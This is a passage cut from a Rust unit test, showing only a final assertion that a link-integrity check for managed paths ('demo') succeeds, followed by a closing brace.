    assert!(crate::managed_paths::drift::check_link_integrity("demo", &md).unwrap());
}
